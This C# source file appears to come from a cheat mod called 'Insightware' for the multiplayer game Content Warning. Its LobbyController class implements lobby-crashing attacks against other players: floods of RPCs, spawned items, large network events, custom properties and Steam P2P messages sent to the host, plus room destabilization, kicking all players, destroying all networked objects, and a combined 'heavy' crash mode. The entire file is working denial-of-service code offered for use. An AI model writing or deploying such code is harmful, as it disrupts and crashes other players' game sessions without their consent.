using ContentWarning;
using ExitGames.Client.Photon;
using Photon.Pun;
using Photon.Realtime;
using Steamworks;
using System;
using System.Collections;
using System.Collections.Generic;
using System.Linq;
using System.Reflection;
using UnityEngine;
using Hashtable = ExitGames.Client.Photon.Hashtable;

namespace Insightware
{
    public class LobbyController : MonoBehaviour
    {
        private static MainController mainController;
        private static bool initialized = false;
        private static LobbyController _instance;

        public static bool IsCrashing { get; private set; }

        public static void Initialize(MainController controller)
        {
            mainController = controller;
            initialized = true;

            if (_instance == null)
            {
                var go = new GameObject("LobbyControllerRunner");
                UnityEngine.Object.DontDestroyOnLoad(go);
                _instance = go.AddComponent<LobbyController>();
            }

            MainController.logger.LogInfo("🎮 LobbyController инициализирован");
        }

        private static LobbyController GetRunner()
        {
            if (_instance == null) Initialize(mainController);
            return _instance;
        }

        private static bool IsMaster => PhotonNetwork.IsMasterClient;

        // ============================================================
        //  ПРОВЕРКА: мы всё ещё в игре?
        // ============================================================
        private static bool IsStillInGame()
        {
            if (!PhotonNetwork.InRoom) return false;
            var state = PhotonNetwork.NetworkClientState;
            if (state == ClientState.Disconnected) return false;
            if (state == ClientState.Disconnecting) return false;
            if (state == ClientState.PeerCreated) return false;
            return true;
        }

        // ============================================================
        //  ОСТАНОВКА ВСЕХ КРАШ-КОРУТИН
        // ============================================================
        public static void StopAllCrashes()
        {
            IsCrashing = false;
            if (_instance != null)
            {
                _instance.StopAllCoroutines();
                MainController.logger.LogInfo("🛑 Все crash-корутины остановлены");
            }
        }

        private static void StartCrash(IEnumerator coroutine, string logName)
        {
            if (IsCrashing)
            {
                MainController.logger.LogInfo($"[Crash] {logName} пропущен — уже идёт краш");
                return;
            }

            IsCrashing = true;
            MainController.logger.LogInfo($"[Crash] Запуск: {logName}");
            GetRunner().StartCoroutine(coroutine);
        }

        private void Update()
        {
            if (IsCrashing && !IsStillInGame())
            {
                StopAllCrashes();
            }
        }

        // ============================================================
        //  RPC FLOOD
        // ============================================================
        public static void CrashLobbyRPCFlood()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (IsMaster)
                StartCrash(RpcFloodHost(), "RPC Flood (HOST)");
            else
                StartCrash(RpcFloodClient(), "RPC Flood (CLIENT)");
        }

        private static IEnumerator RpcFloodHost()
        {
            var views = UnityEngine.Object.FindObjectsOfType<PhotonView>();
            if (views.Length == 0)
            {
                MainController.logger.LogError("No PhotonViews found!");
                StopAllCrashes();
                yield break;
            }

            var bigPayload = new byte[2048];
            new System.Random().NextBytes(bigPayload);

            for (int i = 0; i < 20000; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                foreach (var view in views)
                {
                    if (view == null) continue;
                    try
                    {
                        view.RPC("RPC_DoesNotExist_Flood", RpcTarget.Others, bigPayload);
                        view.RPC("RPCA_SyncTransform", RpcTarget.Others,
                            new object[] { Vector3.zero, Quaternion.identity });
                        view.RPC("RPCA_SlowFor", RpcTarget.Others, new object[] { 0.001f, 999f });
                    }
                    catch { }
                }

                if (i % 50 == 0) yield return null;
            }

            MainController.logger.LogInfo("💥 RPC flood HOST done");
            StopAllCrashes();
        }

        private static IEnumerator RpcFloodClient()
        {
            if (Player.localPlayer == null || Player.localPlayer.refs == null
                || Player.localPlayer.refs.view == null)
            {
                MainController.logger.LogError("No local PhotonView!");
                StopAllCrashes();
                yield break;
            }

            var myView = Player.localPlayer.refs.view;
            var bigPayload = new byte[2048];
            new System.Random().NextBytes(bigPayload);

            for (int i = 0; i < 20000; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    myView.RPC("RPC_DoesNotExist_Flood", RpcTarget.Others, bigPayload);
                    myView.RPC("RPCA_SyncTransform", RpcTarget.Others,
                        new object[] { Vector3.one * 99999f, Quaternion.identity });
                }
                catch { }

                if (i % 50 == 0) yield return null;
            }

            MainController.logger.LogInfo("💥 RPC flood CLIENT done");
            StopAllCrashes();
        }

        // ============================================================
        //  INSTANTIATE FLOOD
        // ============================================================
        public static void CrashLobbyInstantiateFlood()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (!IsMaster)
            {
                Notification.Error("Crash", "Only HOST can instantiate!", NotificationDuration.med);
                return;
            }

            var items = UnityEngine.Object.FindObjectsOfType<ItemInstance>();
            if (items.Length == 0)
            {
                MainController.logger.LogError("No items found to duplicate!");
                return;
            }

            Item randomItem = items[UnityEngine.Random.Range(0, items.Length)].item;
            StartCrash(InstantiateFloodCoroutine(randomItem), "Instantiate Flood");
        }

        private static IEnumerator InstantiateFloodCoroutine(Item randomItem)
        {
            for (int i = 0; i < 5000; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    Vector3 spawnPos = new Vector3(
                        UnityEngine.Random.Range(-100f, 100f),
                        UnityEngine.Random.Range(-20f, 20f),
                        UnityEngine.Random.Range(-100f, 100f));

                    if (Player.localPlayer != null)
                    {
                        Player.localPlayer.RequestCreatePickup(
                            randomItem,
                            new ItemInstanceData(Guid.NewGuid()),
                            spawnPos,
                            Quaternion.identity);
                    }
                }
                catch { }

                if (i % 20 == 0) yield return null;
            }

            MainController.logger.LogInfo("💥 Instantiate flood done");
            StopAllCrashes();
        }

        // ============================================================
        //  MEMORY / BIG PAYLOAD
        // ============================================================
        public static void CrashLobbyMemoryLeak()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            StartCrash(BigPayloadFlood(), "Big Payload Flood");
        }

        private static IEnumerator BigPayloadFlood()
        {
            var opts = new RaiseEventOptions { Receivers = ReceiverGroup.Others };
            var send = SendOptions.SendReliable;

            for (int i = 0; i < 500; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    var payload = new object[] { new byte[100_000] };
                    new System.Random().NextBytes((byte[])payload[0]);
                    PhotonNetwork.RaiseEvent(210, payload, opts, send);
                }
                catch { }

                yield return null;
            }

            MainController.logger.LogInfo("💥 Big payload flood done");
            StopAllCrashes();
        }

        // ============================================================
        //  DESTROY EVERYTHING
        // ============================================================
        public static void DestroyEverything()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (!IsMaster)
            {
                Notification.Error("Crash", "Only HOST can destroy!", NotificationDuration.med);
                return;
            }

            StartCrash(DestroyEverythingCoroutine(), "Destroy Everything");
        }

        private static IEnumerator DestroyEverythingCoroutine()
        {
            int destroyedCount = 0;

            var views = UnityEngine.Object.FindObjectsOfType<PhotonView>();
            foreach (var view in views)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }
                if (view == null || !view.IsMine) continue;
                try { PhotonNetwork.Destroy(view.gameObject); destroyedCount++; }
                catch { }
                if (destroyedCount % 20 == 0) yield return null;
            }

            var items = UnityEngine.Object.FindObjectsOfType<ItemInstance>();
            foreach (var item in items)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }
                if (item == null) continue;
                try { UnityEngine.Object.Destroy(item.gameObject); destroyedCount++; }
                catch { }
                if (destroyedCount % 20 == 0) yield return null;
            }

            var pickups = UnityEngine.Object.FindObjectsOfType<Pickup>();
            foreach (var pickup in pickups)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }
                if (pickup == null) continue;
                try { UnityEngine.Object.Destroy(pickup.gameObject); destroyedCount++; }
                catch { }
                if (destroyedCount % 20 == 0) yield return null;
            }

            var monsters = UnityEngine.Object.FindObjectsOfType<Player>()
                .Where(p => p != null && p.ai).ToArray();

            foreach (var monster in monsters)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }
                if (monster?.refs?.view == null) continue;
                try { PhotonNetwork.Destroy(monster.refs.view.gameObject); destroyedCount++; }
                catch { }
                if (destroyedCount % 20 == 0) yield return null;
            }

            MainController.logger.LogInfo($"💥 Destroyed {destroyedCount} objects!");
            Notification.Info("Crash", $"Destroyed {destroyedCount} objects!", NotificationDuration.med);
            StopAllCrashes();
        }

        // ============================================================
        //  KICK ALL
        // ============================================================
        public static void KickAllPlayers()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (!IsMaster)
            {
                Notification.Error("Crash", "Only HOST can kick!", NotificationDuration.med);
                return;
            }

            try
            {
                var players = PhotonNetwork.CurrentRoom?.Players?.Values?.ToArray()
                              ?? new Photon.Realtime.Player[0];
                int kicked = 0;

                foreach (var p in players)
                {
                    if (p == null || p.IsMasterClient || p == PhotonNetwork.LocalPlayer) continue;
                    try { PhotonNetwork.CloseConnection(p); kicked++; }
                    catch { }
                }

                MainController.logger.LogInfo($"👢 Kicked {kicked} players");
                Notification.Info("Crash", $"Kicked {kicked} players!", NotificationDuration.med);
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Kick all error: {ex.Message}");
            }
        }

        // ============================================================
        //  LOCAL FREEZE
        // ============================================================
        public static void CrashLobbyInfiniteLoop()
        {
            StartCrash(LocalInfiniteLoop(), "Local Freeze");
        }

        private static IEnumerator LocalInfiniteLoop()
        {
            while (true)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                var junk = new byte[10_000_000];
                new System.Random().NextBytes(junk);
                yield return null;
            }
        }

        // ============================================================
        //  EVENT FLOOD
        // ============================================================
        public static void CrashLobbyNetworkSpam()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            StartCrash(EventFlood(IsMaster), "Event Flood");
        }

        private static IEnumerator EventFlood(bool isHost)
        {
            var payload = new object[] { new byte[800] };
            new System.Random().NextBytes((byte[])payload[0]);

            var opts = new RaiseEventOptions { Receivers = ReceiverGroup.Others };
            var sendFast = SendOptions.SendUnreliable;

            int total = isHost ? 30000 : 50000;

            for (int i = 0; i < total; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    PhotonNetwork.RaiseEvent(200, payload, opts, sendFast);
                    PhotonNetwork.RaiseEvent(201, payload, opts, sendFast);
                    PhotonNetwork.RaiseEvent(202, payload, opts, sendFast);
                }
                catch { }

                if (i % 100 == 0) yield return null;
            }

            MainController.logger.LogInfo("💥 Event flood done");
            StopAllCrashes();
        }

        // ============================================================
        //  PROPERTY FLOOD
        // ============================================================
        public static void CrashLobbyOverflow()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            StartCrash(PropertyFlood(), "Property Flood");
        }

        private static IEnumerator PropertyFlood()
        {
            for (int i = 0; i < 5000; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    var props = new Hashtable();
                    for (int j = 0; j < 30; j++)
                    {
                        props[$"flood_{i}_{j}"] = new string('X', 200);
                    }

                    PhotonNetwork.LocalPlayer.SetCustomProperties(props);

                    if (IsMaster && PhotonNetwork.CurrentRoom != null)
                    {
                        PhotonNetwork.CurrentRoom.SetCustomProperties(props);
                    }
                }
                catch { }

                if (i % 20 == 0) yield return null;
            }

            MainController.logger.LogInfo("💥 Property flood done");
            StopAllCrashes();
        }

        // ============================================================
        //  EXCEPTION
        // ============================================================
        public static void CrashLobbyException()
        {
            try
            {
                Notification.Info("Crash", "Throwing exception (local)", NotificationDuration.med);
                throw new Exception("Lobby crash initiated by Insightware!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Crash exception: {ex.Message}");
            }
        }

        // ============================================================
        //  DESTABILIZE
        // ============================================================
        public static void DestabilizeRoom()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (!IsMaster)
            {
                Notification.Error("Crash", "Only HOST can destabilize!", NotificationDuration.med);
                return;
            }

            MainController.logger.LogInfo("💥 Destabilizing room...");
            Notification.Info("Crash", "Destabilizing room!", NotificationDuration.med);

            if (PhotonNetwork.CurrentRoom != null)
            {
                PhotonNetwork.CurrentRoom.IsOpen = false;
                PhotonNetwork.CurrentRoom.IsVisible = false;
                PhotonNetwork.CurrentRoom.MaxPlayers = 0;

                Hashtable properties = new Hashtable();
                for (int i = 0; i < 100; i++)
                {
                    properties["crash_prop_" + i] = new string('X', 10000);
                }
                PhotonNetwork.CurrentRoom.SetCustomProperties(properties);

                try
                {
                    var roomField = typeof(PhotonNetwork).GetField("room",
                        BindingFlags.NonPublic | BindingFlags.Static);
                    roomField?.SetValue(null, null);
                }
                catch { }
            }

            MainController.logger.LogInfo("💥 Room destabilized!");
        }

        // ============================================================
        //  CHANGE ROOM NAME
        // ============================================================
        public static void ChangeRoomName(string newName)
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            if (!IsMaster)
            {
                Notification.Error("Crash", "Only HOST can change room name!", NotificationDuration.med);
                return;
            }

            if (PhotonNetwork.CurrentRoom == null)
            {
                MainController.logger.LogError("Room is null!");
                return;
            }

            var roomType = PhotonNetwork.CurrentRoom.GetType();
            var nameField = roomType.GetField("name",
                BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Instance);

            if (nameField != null)
            {
                nameField.SetValue(PhotonNetwork.CurrentRoom, newName);
                MainController.logger.LogInfo($"Room name changed to: {newName}");
                Notification.Info("Room", "Room name changed!", NotificationDuration.med);
            }
            else
            {
                var nameProperty = roomType.GetProperty("Name",
                    BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Instance);

                if (nameProperty != null && nameProperty.CanWrite)
                {
                    nameProperty.SetValue(PhotonNetwork.CurrentRoom, newName);
                    MainController.logger.LogInfo($"Room name changed to: {newName}");
                    Notification.Info("Room", "Room name changed!", NotificationDuration.med);
                }
                else
                {
                    MainController.logger.LogError("Cannot change room name!");
                }
            }
        }

        // ============================================================
        //  STEAM P2P FLOOD
        // ============================================================
        public static void CrashSteamP2PFlood()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            StartCrash(SteamP2PFloodCoroutine(), "Steam P2P Flood");
        }

        private static IEnumerator SteamP2PFloodCoroutine()
        {
            var host = PhotonNetwork.MasterClient;
            if (host == null)
            {
                MainController.logger.LogWarning("Master client is null");
                StopAllCrashes();
                yield break;
            }

            ulong hostSteamId = 0;
            try { ulong.TryParse(host.UserId, out hostSteamId); }
            catch { }

            if (hostSteamId == 0)
            {
                MainController.logger.LogWarning("Host SteamID not found");
                StopAllCrashes();
                yield break;
            }

            var data = new byte[8192];
            new System.Random().NextBytes(data);

            IntPtr ptr = System.Runtime.InteropServices.Marshal.AllocHGlobal(data.Length);
            System.Runtime.InteropServices.Marshal.Copy(data, 0, ptr, data.Length);

            try
            {
                for (int i = 0; i < 5000; i++)
                {
                    if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                    try { SendP2POnce(hostSteamId, ptr, data.Length); }
                    catch { }

                    if (i % 50 == 0) yield return null;
                }
            }
            finally
            {
                System.Runtime.InteropServices.Marshal.FreeHGlobal(ptr);
            }

            MainController.logger.LogInfo("💥 Steam P2P flood done");
            StopAllCrashes();
        }

        private static void SendP2POnce(ulong steamId, IntPtr ptr, int size)
        {
            var identity = default(SteamNetworkingIdentity);
            identity.SetSteamID(new CSteamID(steamId));

            SteamNetworkingMessages.SendMessageToUser(ref identity, ptr, (uint)size, 8, 0);
        }

        // ============================================================
        //  COMBINED HEAVY
        // ============================================================
        public static void CrashCombinedHeavy()
        {
            if (!PhotonNetwork.InRoom)
            {
                Notification.Error("Crash", "Not in room!", NotificationDuration.med);
                return;
            }

            MainController.logger.LogInfo("🔥 Combined heavy started");
            Notification.Info("Crash", "🔥 COMBINED HEAVY start", NotificationDuration.med);

            IsCrashing = true;
            var runner = GetRunner();

            runner.StartCoroutine(EventFlood(IsMaster));
            runner.StartCoroutine(PropertyFlood());
            runner.StartCoroutine(BigPayloadFlood());

            if (IsMaster)
            {
                runner.StartCoroutine(RpcFloodHost());
                runner.StartCoroutine(InstantiateFloodRandom());
            }
            else
            {
                runner.StartCoroutine(RpcFloodClient());
                runner.StartCoroutine(SteamP2PFloodCoroutine());
            }
        }

        private static IEnumerator InstantiateFloodRandom()
        {
            var items = UnityEngine.Object.FindObjectsOfType<ItemInstance>();
            if (items.Length == 0) yield break;

            Item randomItem = items[UnityEngine.Random.Range(0, items.Length)].item;

            for (int i = 0; i < 3000; i++)
            {
                if (!IsStillInGame()) { StopAllCrashes(); yield break; }

                try
                {
                    Vector3 spawnPos = new Vector3(
                        UnityEngine.Random.Range(-100f, 100f),
                        UnityEngine.Random.Range(-20f, 20f),
                        UnityEngine.Random.Range(-100f, 100f));

                    if (Player.localPlayer != null)
                    {
                        Player.localPlayer.RequestCreatePickup(
                            randomItem,
                            new ItemInstanceData(Guid.NewGuid()),
                            spawnPos,
                            Quaternion.identity);
                    }
                }
                catch { }

                if (i % 20 == 0) yield return null;
            }
        }
    }
}